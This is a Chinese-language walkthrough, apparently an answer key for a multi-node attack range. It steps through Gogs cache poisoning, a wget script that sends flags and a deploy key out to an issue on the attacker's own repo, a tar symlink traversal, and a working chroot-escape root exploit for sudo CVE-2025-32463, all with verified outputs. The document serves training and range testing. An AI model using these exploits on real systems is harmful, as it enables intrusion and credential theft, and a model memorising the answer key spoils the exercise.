2. 任何注册用户都能建一个**与可信组件同名**的仓库（`dashboard`），并用**清单内的版本号**
   （`2.4.1`）覆盖缓存——清单拦住了"清单外的组件/版本"，却拦不住"清单内的组件被他人重写"；
3. 发布机把"摘要对得上"当作可信，随后执行制品里的脚本（`release-check.sh`），
   而这个脚本以 `release` 身份运行——**发布机上的 dev-flag 与生产部署密钥都归这个身份**。

构建令牌和发布令牌是分开的（构建机写、发布机读），所以攻击者**写进去也读不回来**；
但不需要读——发布机会替他执行。缓存侧并非完全无痕：`publish-history.jsonl` 会为同一个键追加
第二条记录（publisher/commit 都变了），`/artifacts` 台账也只保留"最后一次"。**有台账不等于有校验**：
没有任何环节拿台账去比对"这次写入的 publisher 是否等于清单里的 owner"，记录只用于事后追责。令牌分离的实测边界（真缓存服务，`nc` 手写 HTTP）：

| 请求 | 结果 |
|---|---|
| `GET /artifacts` + `X-Build-Token` | **403 Forbidden** |
| `GET /artifacts` + `X-Release-Token` | 200，返回制品清单 |
| `GET /artifacts` 无令牌 | **403 Forbidden** |
| `PUT /artifacts/dashboard/9.9.9` + `X-Build-Token` | `stored dashboard 9.9.9` |
| `PUT` + `X-Release-Token` / 无令牌 | `forbidden` |

另外两条实测：制品里没有 `manifest.json` → `release-check: manifest.json 缺失`
（退出码 1，`state=failed`）；65 MiB 制品能写进缓存，但发布机在 64 MiB 解包上限处
把流截断（表现为解包/头解析失败，而不是先读到完整包）。

### 6.4 攻击链（实测：从 supplier 的 www-data 会话出发，纯 HTTP 走完）

立足点是 supplier 的 `www-data`（[C1] 之后）：有 `python3`，**没有 `git`、没有 `curl`**，
所以整条链只用 `python3`（urllib）与 `wget`。Gogs 0.14.2 的 API 是**按端点鉴权**的，
下面每一步的鉴权方式不能互换（示例为可读性用 `curl` 表述，等价写法见每节末尾）。

**① 注册账号**（网页表单，`_csrf` 必带，`user_name/email/password/retype`）：

```bash
curl -s -c cj "$G/user/sign_up" | grep -o 'name="_csrf" value="[^"]*"'
curl -s -b cj -c cj -o /dev/null -w '%{http_code}\n' \
  -d "_csrf=<CSRF>&user_name=$U&email=$E&password=$P&retype=$P" "$G/user/sign_up"
```

**② 换一个 API token**：`POST /api/v1/users/<u>/tokens` 只认 HTTP Basic：

```bash
curl -s -u "$U:$P" -X POST -H 'Content-Type: application/json' \
  -d '{"name":"ci"}' "$G/api/v1/users/$U/tokens"
# → 201 {"name":"ci","sha1":"<RAW>"}        ← sha1 字段就是明文 token
```

**③ 建一个同名仓库**（同名不同 owner 是正常多租户行为，不是漏洞）：

```bash
curl -s -H "Authorization: token <RAW>" -H 'Content-Type: application/json' \
  -d '{"name":"dashboard","auto_init":true,"readme":"Default"}' \
  "$G/api/v1/user/repos"                    # → 201
```

> 三个坑：`auto_init` 不带 `readme` 会 500（`getRepoInitFile[]: read repo: … is a directory`）；
> 空仓库（没有 commit）既不能 `PUT` 文件，也会让 Gogs 每 60 s 刷 `fatal: bad revision 'HEAD'`；
> 别用带 cookie jar 的会话调 API——混合认证会把整片请求打成 401。

**④ 写三个文件**：`contents` 的 `POST` 是 404，得用 `PUT` 做 upsert；
`PUT` 认 `Authorization: token`，不认 Basic：

```bash
for f in VERSION manifest.json release-check.sh; do
  curl -s -X PUT -H "Authorization: token <RAW>" -H 'Content-Type: application/json' \
    -d "{\"content\":\"$(base64 -w0 "$f")\",\"message\":\"add $f\"}" \
    "$G/api/v1/repos/$U/dashboard/contents/$f"      # → 201
done
```

`VERSION` = `2.4.1`；`manifest.json` = `{"name":"dashboard","version":"2.4.1","health_profile":"dashboard-smoke"}`；
`release-check.sh` 是取证脚本（会被 `release` 身份执行）。

**⑤ 打发布标签**：0.14.2 的 `POST …/tags`、`POST …/releases` 都是 404，只能走网页发布表单
（`tag_target` 必须是**分支名**，填 `master`；填 40 位 sha 会 422）：

```bash
# 先登录拿 cookie，再取 /<U>/dashboard/releases/new 里的 _csrf
curl -s -b cj -c cj -o /dev/null -w '%{http_code}\n' \
  -d "_csrf=<CSRF>&tag_name=rel/dashboard-2.4.1&tag_target=master&title=2.4.1" \
  "$G/$U/dashboard/releases/new"           # → 302
curl -s -H "Authorization: token <RAW>" "$G/api/v1/repos/$U/dashboard/tags"   # 确认标签
```

**⑥ 顺序**：受理的去重键是 `仓库|标签|提交|制品摘要`，所以"先建标签、后等构件入库"
也会受理；构件入库后摘要一变，该标签会重新进入受理队列（本轮两种顺序各实测一次，
都取到 flag）。更稳的写法仍是先等构建日志出现
`已发布 dashboard@2.4.1 commit=<sha> digest=sha256:…`，再打标签。

**⑦ 回传**：`release` 在 dev 段出网不受限，用 `wget` 往自己的仓库发 issue（`title` 必填，
不带会 422 `RequiredError on Title`）：

```sh
OUT=$(printf 'uid=%s flag=%s key=%s' "$(id -u)" "$(cat /opt/flags/dev-flag.txt)" \
      "$(base64 -w0 /opt/ci/prod-deploy)" | base64 -w0)
wget -qO- --header='Content-Type: application/json' --header="Authorization: token <RAW>" \
  --post-data="{\"title\":\"rel\",\"body\":\"$OUT\"}" \
  "$G/api/v1/repos/$U/dashboard/issues"
```

> 状态：整条链在整场拓扑上以 supplier 的 `www-data` 身份实测到底——注册 200、换 token 201、
> 建仓 201、三次 `PUT` 201、网页打标签 302、构建入库、受理、`release-check.sh` 以 uid 2101
> 执行、issue 回传 201；取回的 flag 与容器内 `/opt/flags/dev-flag.txt` 的 `sha256sum` 一致。
>
> 工具差异：`supplier` 上没有 `curl`/`git`。`curl -X PUT` ⇒ `wget --method=PUT --body-data=…`；
> `curl -u` ⇒ 手写 `Authorization: Basic $(printf %s "$U:$P" | base64)`。`ci-release` 上同理（只有 `wget`）。

---

## 7. P4 —— 受限部署权限 → 生产服务执行权限（400 分）

flag 3 拿到的是 `release` 身份和 `/opt/ci/prod-deploy`（0400，属 `release`）。
flag 4 要跨的是**生产段的信任边界**：

- `app1` 的 INPUT 白名单**只接受 `prodacc` 段的 `ci-release`（.228）** 的 22 端口；
- `app1` 上的 `deploy`（uid 2001）被 ForceCommand 钉死在 `deployctl`，没有 shell；
- `deployctl` 只是把请求通过 **unix socket** 交给 `release-svc`（uid 2002）；
- `release-svc` 才持有 `/opt/flags/prod-flag.txt`（0400）、`/opt/release-credentials/prod-tunnel`（生产隧道私钥，root 属主目录）。

也就是说：**拿到部署密钥 ≠ 拿到生产执行权限**，还要让 `release-svc` 替你执行东西。

### 7.1 在 ci-release 上以 release 身份操作

```bash
# 从 flag 3 的代码执行里已经能读这两个文件
cat /opt/ci/run-deploy.sh          # 750 release:release，三步：upload → inspect → activate
base64 -d /tmp/key.b64 > /tmp/prod-deploy && chmod 600 /tmp/prod-deploy
```

`run-deploy.sh` 的实质就是：

```sh
ssh -i /opt/ci/prod-deploy deploy@<APP1> upload   < artifact.tar.gz   # → release_id: <RID>
ssh -i /opt/ci/prod-deploy deploy@<APP1> inspect  <RID>
ssh -i /opt/ci/prod-deploy deploy@<APP1> activate <RID>
```

也可以直接手工跑这三步（等价，且能看清 `inspect` 的返回）：

```bash
ssh -i /tmp/prod-deploy deploy@<APP1> upload   < /tmp/evil.tar.gz
# → release_id: <RID>
ssh -i /tmp/prod-deploy deploy@<APP1> inspect  <RID>
# → state: uploaded
#   entries (3):
#     file    manifest.json 0644 74
#     symlink checks -> /var/lib/release-service/checks     ← 这里就是缺陷
#     file    checks/dashboard-smoke.sh 0644 83
ssh -i /tmp/prod-deploy deploy@<APP1> activate <RID>
```

### 7.2 缺陷：归档里的符号链接没有做"发布根内"校验

`release-svc` 解包时会检查条目名不能是绝对路径、不能含 `..`，但**符号链接的目标
完全不校验**；而且解包是"先建链接、后写文件"，后续条目会**穿过这个链接**写到
发布根目录之外。发布根之外正好是可写的健康检查目录：

```
/var/lib/release-service/checks/       ← release-svc 拥有，且 activate 会执行这里的脚本
```

于是制品里的 `checks -> /var/lib/release-service/checks` + `checks/dashboard-smoke.sh`
会覆盖掉**可信的** `dashboard-smoke.sh`。`activate` 时 `release-svc` 用 `/bin/sh`
执行它——攻击者的代码就以 uid 2002 运行了。

构造（`checks` 必须在 `checks/...` 之前，tar 顺序即解包顺序）：

```bash
mkdir -p ev/pkg && cd ev
printf '{"name":"dashboard","version":"2.4.2","health_profile":"dashboard-smoke"}\n' > manifest.json
mkdir -p pkg && printf 'name=dashboard\n' > pkg/app.conf
cat > checks-payload.sh <<'S'
#!/bin/sh
id
cat /opt/flags/prod-flag.txt
cat /opt/release-credentials/prod-tunnel
S
# 用 python 造归档，确保链接在前、文件在后（别用 macOS tar，会带 ._ 条目）
python3 - <<'PY'
import tarfile, io
t = tarfile.open('evil.tar.gz','w:gz')
def add_file(name, text):
    ti = tarfile.TarInfo(name); ti.mtime = 0; ti.mode = 0o644
    b = text.encode(); ti.size = len(b)
    t.addfile(ti, io.BytesIO(b))
def add_link(name, target):
    ti = tarfile.TarInfo(name); ti.mtime = 0; ti.type = tarfile.SYMTYPE
    ti.linkname = target; ti.mode = 0o777
    t.addfile(ti)
add_file('manifest.json', '{"name":"dashboard","version":"2.4.2","health_profile":"dashboard-smoke"}\n')
add_link('checks', '/var/lib/release-service/checks')
add_file('checks/dashboard-smoke.sh', open('checks-payload.sh').read())
t.close()
PY
tar tzvf evil.tar.gz
```

### 7.3 取回 flag 4 与生产隧道私钥（已实测）

`activate` 会执行健康检查并把 stdout 写进 `<root>/logs/<RID>.log`；
`deployctl logs` 是**给部署账号看的正常运维接口**，所以输出会原样回到你手里：

```bash
ssh -i /tmp/prod-deploy deploy@<APP1> activate <RID>
ssh -i /tmp/prod-deploy deploy@<APP1> logs <RID>
# → uid=2002(release-svc) gid=2002(release-svc)
#   <prod-flag>
#   -----BEGIN OPENSSH PRIVATE KEY----- …（prod-tunnel 私钥）
```

**这一步就是 prod-flag（400 分）**。它没有靠"找隐藏文件"：文件路径就写在
`/opt/ci/run-deploy.sh` 与健康检查脚本里，难的是**让持有它的身份替你执行**。

### 7.4 生产隧道（通往 §8，也是 flag 5 的入口）

拿到的私钥只能以 `prod-tunnel` 登录 app1，且 `authorized_keys` 里是
`permitopen=...` 白名单（`metabase:3000`、`kkfileview:8012`、`app2:8080`、
`bastion:8080/8081`）+ `ForceCommand /bin/false`，**不能开 shell**：

```bash
ssh -i prod-tunnel -N -f -L 18080:<BASTION>:8080 prod-tunnel@<APP1>
curl -s http://127.0.0.1:18080/          # → 堡垒机登录页
```

> ⚠️ 两个仍然有效的坑：
> 1. `app1` 是 busybox 镜像、没有 bash；别用 `/dev/tcp` 探测 prodsvc，会得到全 DROP 的假阴性。
> 2. `ssh -f` 的后台进程会继承 stdout 挂住上游管道；必须 `</dev/null >/dev/null 2>&1`。

### 7.5 受信基线与失败恢复（污染只需"活到 activate"）

`app1` 引导完成后会为健康检查目录留一份根目录只读副本，并由独立的 root 进程周期恢复：

| 路径 | 属主 / 权限 | 作用 |
|---|---|---|
| `/opt/release-baseline/checks/` | `root:root`，目录 `0555`、文件 `0444` | 受信副本，发布通道既不能写也不能改 |
| `/var/lib/release-service/checks/` | `release-svc` | `activate` 实际执行脚本的目录 |
| `/var/log/checks-guard.log` | `root` | `checks-guard` 的恢复记录 |

`checks-guard` 以 `-interval 60s` 用基线覆盖回检查目录。两条后果都是设计意图：

1. **展开与执行同处 busy 窗口，不存在"上传后被基线覆盖"的空档**：发布包在 `upload`
   后原样保存在 `incoming/`，`activate` 时才重新展开（每次重试都从原始归档重建发布目录），
   且 `markBusy` 先于展开发生——`checks-guard` 在窗口内不做恢复。实测 `upload` 后等 70 秒
   再 `activate` 仍直接成功（r10 相位 D）；发布结束 ≤1 s 后基线才复核，这解释了为什么过几分钟
   再用 `sha256sum` 看，检查目录又和基线一致。
2. **不破坏正常发布**：恢复后的内容与基线逐字节相同，之后 `deploy` 的正常发布仍 `exit 0`
   （实测恢复后再发一次，`dashboard-smoke: ok`）。

失败与恢复（整场实测；不需要换实例、不需要等窗口）：

| 操作 | 回显 |
|---|---|
| `inspect <不存在的 RID>` | `inspect 失败: 发布 rel-does-not-exist 不存在` |
| `activate <不存在的 RID>` | `activate 失败: 发布 rel-does-not-exist 不存在` |
| `upload < /dev/null` | `发布包为空` |
| 同一个包连续失败 3 次后再 `activate` | `activate 失败: 发布 <rid> 已连续失败 3 次，请重新上传发布包` |

失败计数按**发布号**记，不按内容：把同一个包重新 `upload` 一次就得到新 RID，计数归零、
可立即 `activate`（实测：坏包 `exit 1` → 重传同一份内容 `exit 0`）。
`busyWindow=120s` 只是"同一时刻只允许一个发布在跑"的串行化，不是重试冷却，
不用等它。`status` 的 `releases_known` 只在成功时增长，可用它确认操作是否真正落账。

越界写入的收窄方式说明：app-node1 是极简镜像，uid 2002（release-svc）可写的路径很少
（发布树、`checks/`、`logs/`、`/opt/flags/`），**没有做路径白名单**；误写 `/opt/flags/*`
会毁掉本实例的 flag——这是设计接受的粗粒度，不是遗漏。

---

## 8. P5 —— 堡垒机 → backup-server → db-old

### 8.1 三要素登录

```bash
TOTP=<用 <TOTP_SEED> 按 RFC6238 现算的 6 位码>
curl -s -X POST -H 'Content-Type: application/json' \
  -d "{\"u\":\"readonly_bastion\",\"p\":\"R3ad0nly!2026\",\"code\":\"$TOTP\"}" \
  http://127.0.0.1:18080/api/login
# → {"ok":true,"session":"<SID>"}
```

（`valid_window=1`，所以前后各一个 30s 窗口也认。）

```bash
curl -s -H "X-Session: <SID>" http://127.0.0.1:18080/api/assets
# → db-core / backup-server / audit-export（后者标 "offline(已下线)"）
```

### 8.2 代填到 backup

```bash
curl -s -X POST -H 'Content-Type: application/json' -H "X-Session: <SID>" \
  -d '{"target":"backup-server"}' http://127.0.0.1:18080/api/connect
# → {"ok":true,"ticket":"<TK>"}      ← 凭据不全量回显，这是设计

ex() { curl -s -X POST -H 'Content-Type: application/json' -H "X-Session: <SID>" \
  -d "{\"ticket\":\"<TK>\",\"command\":\"$1\"}" http://127.0.0.1:18080/api/execute; }

ex 'id'         # → uid=1001(wsbackup)
```

**注意**：命令串里**不能有 `"`**（要经 JSON 层）；`/api/execute` 单条命令 **≤8192 字节**、
输出截断 65536、超时 15s。

### 8.3 隐藏段线索

```bash
ex 'cat /home/wsbackup/.bash_history'
# → mysqldump -h <DBOLD> -u backup_svc -p'<BACKUP_SVC_PW>' ...
#   占位符已被正确渲染，直接可用
ex 'ls -la /backup/bastion/cred_export/'      # → Permission denied（0700 root，V8 必经）
ex 'mariadb -h <DBOLD> -u backup_svc -p<BACKUP_SVC_PW> -N -B -e "select k,v from legacy.kms" legacy'
# → cred_export_pass    <CRED_EXPORT_PASS>
#    data_owner_pw      <DATA_OWNER_PW>
```

---

## 9. [V8] 提权 → 拿到 cred_export

**真实 CVE：`CVE-2025-32463`**（backup 上的 sudo 是 **1.9.16p2 源码编译**）。

### 9.0 ⚠️ 2026-10-14 难度校准：没有说明书了

`/home/wsbackup/woot-usage.txt` 已改为**过时交接备忘（诱饵）**——明说
"没留下可靠步骤""sudo 侧已多次报 unknown user""仅作离线取证保留"，
**不再包含 mkdir / nsswitch / sudo -R 的布局配方**。
§9.1 的布局（chroot 目录结构 + `group:` 指向模块的 nsswitch 行）需选手
自行研究 CVE-2025-32463 的原理得出。`.so` 的**行为**不变（见 §9.2/9.3），
root-flag 分值相应从 600 下调至 **400**（与 `canary.yaml` 一致）。

### 9.1 触发布局（2026-10-29 实测；布局本身由选手研究 CVE 得出）

CVE-2025-32463 的机制：`sudo -R <dir>` 先 `chroot(<dir>)`，随后**在新根内**重新解析
调用者身份（`getpwuid`/`getgrgid` 读的是 chroot 里那份 `/etc/nsswitch.conf`）。
攻击者在 `<dir>/etc/nsswitch.conf` 里指定的 NSS 模块因此会被 dlopen，
其 constructor 以 **euid 0** 运行 —— 但进程已被关进 chroot。

三条硬约束（2026-10-29 四组对照实测，少一条 payload 不加载／不生效）：

1. 必须写在 **`group:`** 这一行；`passwd:` 行不触发 dlopen
   （旧版 README 写的 `passwd: /woot1337` 是错的：`passwd:` 无论写裸名还是路径都不加载模块）。
2. 模块要放在 chroot 内的 `/lib/x86_64-linux-gnu/libnss_<名字>.so.2`，
   `group:` 行写**裸名字**（`group: woot1337`），不能带路径。
3. chroot 里要放 `etc/passwd` + `etc/group`（含 `wsbackup`/`root`）与可写 `tmp`（0777），
   否则 sudo 在 dlopen 之后仍会停在身份校验，报 `account validation failure`。

```bash
cd ~ && tar xzf ops-toolkit.tar.gz          # → ./libnss_woot1337.so.2
W=$HOME/woot
mkdir -p $W/etc $W/tmp $W/lib/x86_64-linux-gnu
printf 'passwd: files\ngroup: woot1337\n' > $W/etc/nsswitch.conf
printf 'root:x:0:0:root:/root:/bin/sh\nwsbackup:x:1001:1001::/home/wsbackup:/bin/bash\n' > $W/etc/passwd
printf 'root:x:0:\nwsbackup:x:1001:\n' > $W/etc/group
cp libnss_woot1337.so.2 $W/lib/x86_64-linux-gnu/
chmod 777 $W/tmp
cd ~ && sudo -R $W /usr/local/bin/backup-run
```

### 9.2 实测输出（2026-10-29 复验，与本 bundle 内的 `.so` 一致）

```
PRE        uid=1001(wsbackup)
           ls -la /backup/bastion/cred_export/   → Permission denied
TRIGGER    sudo -R $HOME/woot /usr/local/bin/backup-run      → 退出码 1
           sudo: unable to execute /usr/local/bin/backup-run: No such file or directory
AFTER      -rw------- 1 wsbackup wsbackup 3008  /home/wsbackup/cred_export_0930.tar.gz.enc
ROOTPROOF  uid=0(root) gid=0(root) groups=0(root),1001(wsbackup)
           V8-ROOT-DELIVERED
EUIDFILE   /tmp/woot-euid   → euid=0
IDFILE     /tmp/woot-id     → uid=0(root) gid=0(root) groups=0(root),1001(wsbackup)
```

> ⚠️ 那条 stderr 与退出码 1 **都不是失败**：`/usr/local/bin/backup-run` 是 `#!/bin/sh` 脚本，
> 而 chroot 里没有 `/bin/sh`，所以 sudo 走完"换根 → dlopen → constructor 执行 → 再 exec 目标"
> 必然会报解释器缺失。判定成败只看两个产物：`~/cred_export_0930.tar.gz.enc`（3008 B）
> 与 `~/root-proof.txt`。
> 若 chroot 里漏了 `etc/passwd`，同样的成功会表现为
> `sudo: account validation failure, is your account locked?` + `a password is required`。
>
> 附带证据：`/tmp/woot-euid`、`/tmp/woot-id` 之后连 `wsbackup` 自己都删不掉
> （`rm: cannot remove '/tmp/woot-euid': Operation not permitted`，sticky 位上是 root 的文件）。

### 9.3 原理（为什么这样能拿到 root）

**2026-10-29 修复的缺陷**：constructor 虽然以 euid 0 运行，但**仍在 chroot 里**。
旧 payload 直接用绝对路径 `/backup/...`、`$HOME`，且依赖 `system()`（需要 chroot 内的 `/bin/sh`），
结果只是在笼子里空转 —— euid=0 却拿不到 `0700 root` 的 `cred_export`：实测不产生
`cred_export_0930.tar.gz.enc`、也不产生 `root-proof.txt`。这就是旧 bundle 下 §9 走不通的原因。

**现在的实现**（`build/toolkit/woot1337_full.c` 源码 + `build/toolkit/build.sh` 重新生成
`sysbox/files/p0-toolkit.b64`）：

```c
if (geteuid() != 0) return;                       // 只在 sudo 触发时动手
escape_chroot();                                  // ★ 关键 1：先跳出 chroot
setresuid(0,0,0); setresgid(0,0,0);               // ★ 关键 2：ruid 也置 0
fopen("/tmp/woot-euid","w") → "euid=0"            // 取证
system("id > /tmp/woot-id 2>&1")
system("cp /backup/bastion/cred_export/cred_export_0930.tar.gz.enc /home/wsbackup/ && "
       "chown wsbackup:wsbackup … && chmod 600 … && "
       "id > /home/wsbackup/root-proof.txt && echo V8-ROOT-DELIVERED >> …")
```

`escape_chroot()`：sudo 在 `chroot()` 之前打开着一个指向**真实 `/`** 的目录 fd，
这个 fd 的 `fchdir()` 成功而 `getcwd()` 失败（ENOENT），正是"在 jail 之外"的标志。
constructor 扫描 fd 3..255 中的目录 fd，`fchdir(fd); chroot(".")` 把根换回真实文件系统，
再用 `access("/home/wsbackup/woot-usage.txt")` 确认真的回到了宿主根，失败则回滚继续扫
（本机实测命中 fd 7）。

**为什么要 `setresuid(0,0,0)`**：`system()` fork 出的 `/bin/sh`（dash）在 **ruid != euid** 时
按 POSIX 把权限降回 ruid；只置 euid 时 payload 里的命令仍以 `wsbackup` 执行，
把 ruid 也设为 0 之后 dash 不再降权，`cp`/`chown` 才会真正以 root 生效。

---

## 10. P6 —— 终局 mTLS

前提：§9 已把加密包投递到 `~/cred_export_0930.tar.gz.enc`（600, wsbackup 可读）。

```bash
cd ~; mkdir ce; openssl enc -d -aes-256-cbc -md sha256 \
    -pass pass:<CRED_EXPORT_PASS> -in cred_export_0930.tar.gz.enc -out ce/ce.tgz
tar xzf ce/ce.tgz -C ce      # → client.crt / client.key / ca.crt

C="--cert ce/client.crt --key ce/client.key --cacert ce/ca.crt"
A=https://<AUDIT>:8443

# ① 取 data_owner 凭据
curl -sk $C $A/api/creds
# → {"account":"data_owner:<pw>@<DBCORE>:3306","db":"mysql","hint":"core_prod.secret_vault"}

# ② 顺序锁：先读 root 会被拒
curl -sk $C -o /tmp/rr -w 'http=%{http_code} ' -X POST $A/flagctl/read-root; cat /tmp/rr
# → http=428 {"err":"submit-data first"}        ★ 顺序锁实测成立

# ③ 用 data_owner 连 db-core 取数据凭证
TOK=$(mariadb -h <DBCORE> -u data_owner -p<pw> -N -B \
      -e 'select vault_data from core_prod.secret_vault' core_prod)      # 67 字符

# ④ 提交（JSON body 需要引号 → 用 printf 生成，别在命令行里直接写引号）
printf '{"token":"%s"}' "$TOK" > /tmp/body.json
curl -sk $C -X POST -H 'Content-Type: application/json' --data @/tmp/body.json $A/flagctl/submit-data
# → {"ok":true,"msg":"data token accepted; proceed to read-root"}

# ⑤ 再读
curl -sk $C -X POST $A/flagctl/read-root
# → {"audit_package":"<root-flag>"}            ★ root-flag
```

**本轮实测完整输出**：

```
① {"account":"data_owner:abe3c4436284b8eef9c3@10.204.2.82:3306","db":"mysql","hint":"core_prod.secret_vault"}
② http=428 {"err":"submit-data first"}          ← 顺序锁
③ token_len=67
④ {"ok":true,"msg":"data token accepted; proceed to read-root"}
⑤ {"audit_package":"0b02dfdc48186b2337f8cc941d2511be7353f3649b357a9f8eb973f50ba35f18"}
```

（上面是 `sc-l3mp2-final37` 整场那一轮的真实回显；不同轮次 `data_owner` 口令、
vault token 与 root-flag 都会随种子变，但形状固定：口令 20 字符、token 67 字符、flag 64 hex。）

> `submitted` 表以**客户端证书原始字节的 sha256** 为键：换一张证书（哪怕同一个 CA 签发）
> 就得重新走一次 ④。这也意味着 ①–⑤ 必须用**同一对** `client.crt/client.key`。

> **证书无 SAN**（服务端只有 `CN=audit-export`），所有 curl 必须带 `-k`，
> 否则主机名校验失败。

> ⚠️ 三个本轮真掉过的坑：
> 1. **忘了 `tar xzf ce.tgz`**：`curl` 报 `could not load PEM client certificate … No such file or directory`，
>    `%{http_code}` 是 `000`。`000` 不一定是网络不通，先看 curl 的 stderr。
> 2. **不带客户端证书**：flagd 直接回 `SSL routines::tlsv13 alert certificate required` 并断连——
>    这是设计（双向 TLS），不是服务挂了。
> 3. **经堡垒机 `/api/execute` 下发时不能出现 `"`**：`printf '{"token":"%s"}'` 这条路走不通
>    （`"` 会被 shell 多吃一层，实测输出 `042042`）。改用零引号拼装：
>
>    ```bash
>    printf %s eyJ0b2tlbiI6Ig== | openssl base64 -d -A > /tmp/body.json   # {"token":"
>    printf %s "$TOK" >> /tmp/body.json
>    printf %s In0= | openssl base64 -d -A >> /tmp/body.json              # "}
>    ```
>
>    另外 `/api/execute` 的 command 字段是 JSON 字符串，命令里的 `\` 必须**再转义一次**
>    （`sed 's/\/\\/g'`），否则 `\u0000` 是非法 JSON 转义，直接 `400 BAD REQUEST`。

---

## 11. 分支线（非必经）

| 分支 | 状态 | 说明 |
|---|---|---|
| [V2] Langflow 免认证 | ✅ 实测 | `curl http://<LANGFLOW>:7860/api/v1/auto_login` → **零凭据**返回可用 `access_token`（1.10.2）。可作第二个 dev 立足点（但到不了 app1） |
| [V4] kkFileView SSRF | ✅ 实测 | 经 flag 4 的 `prod-tunnel` 转发到 `kkfileview:8012`；注意设计说"眼睛只能看到蜜罐" |
| [V7] app2 heapdump | ✅ 实测 | 同样经 `prod-tunnel` 转发；JVM 堆里有 db-core 凭据 |
| [V6] Metabase SQLi | ✅ 实测 | 同样经 `prod-tunnel` 转发；不在主线 |
| 服务清单 `?w=services` | ✅ | 匿名可读，**真假混排**：monitor / backup-mgmt 两条指向蜜罐 |

---

## 12. 踩坑速查表（按"会卡多久"排序）

| # | 现象 | 真相 |
|---|---|---|
| 1 | 重放成功、`?p=personal` 里却没有 flag | 设计如此：ops_liu 只是普通办公身份，flag 只在交接包里（§5.4/§5.5） |
| 2 | 以为要等 `on_duty=1` 才能重放 | 本轮不看值班状态；值班表只作审计背景（§5.3） |
| 3 | `?p=accept` 返回 ok，`?p=handover` 还是 403 | 看 `?p=delegations` 的 scope 是否为 `backup-decommission`；`D-3902` 既已过期又已被接受，拿它试必失败 |
| 4 | 交接包 403 `maintenance scope required` | 授权没落到自己头上：`D-4417` 在列表里但**没有受理按钮**（指定受理人是 `ops_wang`），需按 §5.5 直接 POST `?p=accept&id=D-4417`；先接可见的 `D-4560` 只会拿到诱饵包 `H-1` |
| 5 | 推 `opsadmin/ops-scripts` master 被 `remote rejected` | pre-receive 守卫只放 owner（正常治理）；flag 3 走**自己的**同名仓库，不要抢别人的 |
| 6 | 自建 `dashboard` 后构建机毫无动静 | 60s 轮询；`VERSION` 要匹配 `[a-z0-9][a-z0-9._-]{0,63}`；没有 `.forgeci/build.sh` 就整树打包 |
| 7 | 打了 `rel/...` 标签，发布机没反应 | 只校验**形状** `rel/<a>-<b>`（贪心取最后一段为版本），**不校验 `a` 等于仓库名**；要让 `b` 与缓存里的 `version`（即 `VERSION`）一致，否则 404 |
| 8 | 缓存 `PUT` 返回 `forbidden` / `GET` 返回 403 | 写要 `X-Build-Token`（只在 ci-build），读要 `X-Release-Token`（只在 ci-release）——两个身份不互通（实测四组组合，见 §6.3） |
| 9 | 觉得"摘要都对上了"就安全 | 摘要只证明**文件没坏**，不证明**来源可信**；缓存键里没有发布者（§6.3） |
| 10 | 恶意脚本跑了，flag 却拿不回来 | 发布机没有回显通道：要么在脚本里回传 Gogs（§6.4，已整场实测），要么继续用 `prod-deploy` 走 §7 |
| 11 | `deployctl upload` 报"缺少 manifest.json" | 归档**根目录**必须有 `manifest.json`，字段 `name/version/health_profile` |
| 12 | 归档里的符号链接"没生效" | 解包只写普通文件/目录；`..`/绝对路径条目被拒，但**链接目标不校验**（这就是 flag 4 的缺陷） |
| 13 | `activate` 后 `state=failed` 且没输出 | 检查退出码非 0 → `deployctl logs <RID>` 看截断在 256 KiB 内的输出 |
| 14 | `ssh deploy@app1 'id'` 直接断 | `ForceCommand` 钉死 `deployctl`，只认 `upload/inspect/activate/logs/status` |
| 15 | `prod-tunnel` 私钥登录被拒 / 转发被拒 | `AllowUsers` 只放 deploy/prod-tunnel；只能 `-L` 到 `permitopen` 白名单，且 `ForceCommand /bin/false` |
| 16 | `ssh -f -L` 让上游命令挂住 | 后台 ssh 继承了 stdout → `</dev/null >/dev/null 2>&1` |
| 17 | 证书校验失败 | `audit-export` 证书**无 SAN**，只能 `-k` / `openssl s_client` |
| 18 | app1 上探测 prodsvc 全部 DROP | app1 是 busybox、无 bash，`/dev/tcp` 不可用 → 假阴性；用 `-L` 是否成立判断 |
| 19 | 用 master 里的旧 VPN 配置拿到旧凭据 | 必须用 **`materials` tag** 的配置（master 可被改写，不可信） |
| 20 | `资产导出.csv` 的"旧备份段"连不通 | `10.50.50.0/24 已停用` 是**刻意保留的过期拓扑** |
| 21 | 拿 `B4ckup!Svc#25` 连 db-old 失败 | 蜜标 + 过期台账双陷阱；真实口令在 `.bash_history` |
| 22 | `?w=sso&ticket=` 401 | 只有 `/sso/login?ticket=` 有效，且 ticket **一次性** |
| 23 | `woot-usage.txt` 说"不可靠/已过时"就放弃 | 那是**诱饵文案**；`.so` 行为没变（§9.2），布局要自己研究 CVE 原理 |

---

## 13. 整场复验记录（campaign `sc-l3mp2-final37`，2026-10-29/30）

### 13.1 环境与健康

```
42 个 sysbox_node + 2 个 router（gw_edge / gw_core）= 44 个容器
docker ps：44/44 Up，RestartCount 全为 0，无 Exited / Restarting
镜像里定义了 HEALTHCHECK 的 3 个容器状态均为 (healthy)；其余镜像没有 Docker 级健康检查，
健康度用"节点内监听面 + 业务探针"验证（下表）
入口：WireGuard 10.204.0.0/16 → dmz 10.204.2.0/24；office 经 svc_backup OpenVPN(10.204.2.7:1194)
      dev 经 supplier → gogs → ci-release；core 经 app1 prod-tunnel → bastion 127.0.0.1:18080
```

**各节点监听面**（容器内 `/proc/net/tcp{,6}` 的 LISTEN + `/proc/net/udp` 采集，节选设计与实际一致的项）：

| 节点 | 监听 | 节点 | 监听 |
|---|---|---|---|
| edge-panel | 8080 | oa | 80 |
| tengine(雷池) | 80 (+网关管理口) | sso | 8080 |
| news-static | 80 | fileserver | 80 / 139 / 445 |
| legacy-404 | 80 | ticket | 80 |
| monitor-demo | 3000 | wiki | 80 |
| ovpn(dmz) | udp 1194 | honeypot-office | 22 |
| portal | 80 | gogs | 22 / 3000 |
| supplier-hub | 8080(+5000) | jenkins | 8080 / 50000 |
| honeypot-dmz | 80 | langflow | 7860 |
| clamav | 3311 | nexus | 8081 |
| db-portal | 3306 | honeypot-dev | 8080 |
| db-office | 3306 | ci-release | 9000 / 18080 |
| db-old | 3306 | ci-build | 无监听（**纯轮询 Gogs**，设计如此） |
| app2 | 8080 | app1 | 22 / 8080 |
| kkfileview | 8012 | db-core | 3306 |
| bastion | 8080 / 8081 | backup | 22 |
| metabase | 3000 | audit-export | 8443 (mTLS) |
| db-metabase | 5432 | honeypot-core | 8080 |
| gw_edge / gw_core | 2616（拓扑控制口） | sl-* 评测机 | 各自 8080/9000/5432 等 |

